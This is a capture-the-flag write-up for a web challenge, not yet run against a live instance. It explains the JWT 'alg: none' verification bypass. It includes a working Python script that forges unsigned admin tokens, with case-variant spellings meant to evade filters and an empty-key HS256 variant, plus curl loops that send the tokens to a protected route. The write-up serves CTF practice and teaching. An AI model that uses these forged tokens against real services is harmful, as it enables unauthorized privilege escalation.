# Algorithm Free — Solution

| | |
|---|---|
| **Category** | Web |
| **Points** | 250 |
| **Type** | DynamicContainer (isolated HTTP service, internal port 8080) |
| **Status** | 📝 **Not run against a live instance.** The procedure below follows from the challenge text. Endpoint names marked *(discover)* must be read from the instance's `GET /` banner. |
| **Files** | `briefing.txt` is mentioned in the README but was never downloaded (the challenge had no attachment URL). |

## Flag

**Not obtained.** The flag is generated per instance; it has the form `PCC{` + 64 uppercase hex + `}`.

---

## Vulnerability / Concept

**JWT `alg: none` bypass.** A JSON Web Token has three base64url parts:

```
base64url(header) . base64url(payload) . base64url(signature)
{"alg":"HS256","typ":"JWT"}   {"sub":"guest","role":"user"}   HMAC-SHA256(header.payload, secret)
```

The verifier is supposed to recompute the signature using the algorithm the **server** expects. The challenge text says: *"Its verifier supports a development algorithm."* In JWT terms that is the `none` algorithm (RFC 7519 §6, the "unsecured JWT"). It means "no signature required". A verifier that lets the **token's own header** choose the algorithm will accept a token with `{"alg":"none"}` and an empty signature, so anyone can set any claims they like (`role: admin`, `sub: admin`, …).

---

## Step-by-step Procedure

### 0. Reach the instance

```bash
python D:/buraq-ctf/_platform/ctf.py @m21 proxy <ENTRY_ID> 8080
BASE=http://127.0.0.1:8080
```

### 1. Read the API description

The other services in this series answer `GET /` with a JSON banner that has an `api` field describing every route, e.g. `{"name": ..., "story": ..., "api": "POST /upload ... GET /workspace ..."}`.

```bash
curl -s $BASE/ | python -m json.tool
```

From the banner, note:
- the route that **issues** a token *(discover)*, e.g. `POST /login`, `POST /token`, `GET /token`, or a token included in the banner;
- the **protected** route that returns the receipt *(discover)*, e.g. `GET /flag`, `/admin`, `/observatory`, `/receipt`;
- how the token is sent: `Authorization: Bearer <jwt>`, a cookie, or a JSON field.

### 2. Get a legitimate (low-privilege) token

```bash
curl -s -X POST $BASE/<token-route> -H 'Content-Type: application/json' -d '{}'
# or:  curl -s $BASE/<token-route>
```

Call the protected route with it once and note the "forbidden" response (e.g. `403` / `{"error":"..."}`) so you can tell when the bypass works.

### 3. Decode the token

```bash
TOKEN='<paste>'
python -c "import base64,sys
for p in sys.argv[1].split('.')[:2]: print(base64.urlsafe_b64decode(p+'='*(-len(p)%4)).decode())" "$TOKEN"
# {"alg":"HS256","typ":"JWT"}
# {"sub":"guest","role":"viewer", ...}
```

Find the claim(s) that control authorization: `role`, `admin`, `scope`, `sub`, `user`, `tier`, …

### 4. Forge an unsigned token

1. Header → `{"alg":"none","typ":"JWT"}`.
2. Payload → the original claims with the privilege claim raised (`"role":"admin"`, `"admin":true`, …). Keep every other claim (`exp`, `iss`, `aud`, `sub`), because the verifier may still check them. If `exp` is in the past, raise it.
3. Signature → **empty**, but keep the trailing dot: `header.payload.`

### 5. Send the forged token to the protected route

```bash
curl -s -H "Authorization: Bearer $FORGED" $BASE/<protected-route>
```

If plain `none` is rejected, the forge script below also produces the usual filter-evasion spellings (`None`, `NONE`, `nOnE`), a variant without the trailing dot, and an HS256 token signed with an **empty** key, which is another common "development" mode.

---

## Key Insight

The server lets the **attacker-controlled header** decide how, or whether, the token is verified. Once `alg` is `none` there is no secret to guess. The "signature" is an empty string and the claims are whatever you write.

---

## Payload / Commands

### Forge script (stdlib only)

```python
#!/usr/bin/env python3
"""usage: python forge.py <original_jwt> '{"role":"admin"}'"""
import base64, hashlib, hmac, json, sys, time

def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def unb64u(s): return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))

orig, overrides = sys.argv[1], json.loads(sys.argv[2])
hdr = json.loads(unb64u(orig.split(".")[0]))
claims = json.loads(unb64u(orig.split(".")[1]))
claims.update(overrides)
if "exp" in claims:
    claims["exp"] = int(time.time()) + 86400
body = b64u(json.dumps(claims, separators=(",", ":")).encode())

for alg in ("none", "None", "NONE", "nOnE"):
    h = dict(hdr, alg=alg)
    head = b64u(json.dumps(h, separators=(",", ":")).encode())
    print(f"{alg} {head}.{body}.")
    if alg == "none":
        print(f"{alg}-nodot {head}.{body}")

head = b64u(json.dumps(dict(hdr, alg="HS256"), separators=(",", ":")).encode())
sig = b64u(hmac.new(b"", f"{head}.{body}".encode(), hashlib.sha256).digest())
print(f"HS256-empty {head}.{body}.{sig}")
```

### Try every variant against the protected route

```bash
python forge.py "$TOKEN" '{"role":"admin"}' | while read -r name tok; do
  printf '%-12s ' "$name"
  curl -s -H "Authorization: Bearer $tok" $BASE/<protected-route> | head -c 200; echo
done
```

### Minimal hand-made token (if the service needs no original claims)

```bash
# {"alg":"none","typ":"JWT"} . {"role":"admin","sub":"admin"} .
FORGED='eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJyb2xlIjoiYWRtaW4iLCJzdWIiOiJhZG1pbiJ9.'
curl -s -H "Authorization: Bearer $FORGED" $BASE/<protected-route>
```

If the service reads the token from a cookie or a JSON field instead of `Authorization`, send it there, e.g. `-b "token=$FORGED"` or `-d "{\"token\":\"$FORGED\"}"`.

---

## Verification

1. **Control:** the genuine low-privilege token gets the "forbidden" response on the protected route, and so does a token whose payload you edited but which still says `HS256` (the signature no longer matches). This shows that the signature normally *is* checked.
2. **Bypass:** the `alg:none` token gets a different, successful response from the same route.
3. **Flag format:**
   ```bash
   curl -s -H "Authorization: Bearer $FORGED" $BASE/<protected-route> | grep -oE 'PCC\{[0-9A-F]{64}\}'
   ```
   The flag is valid only for the instance that produced it.
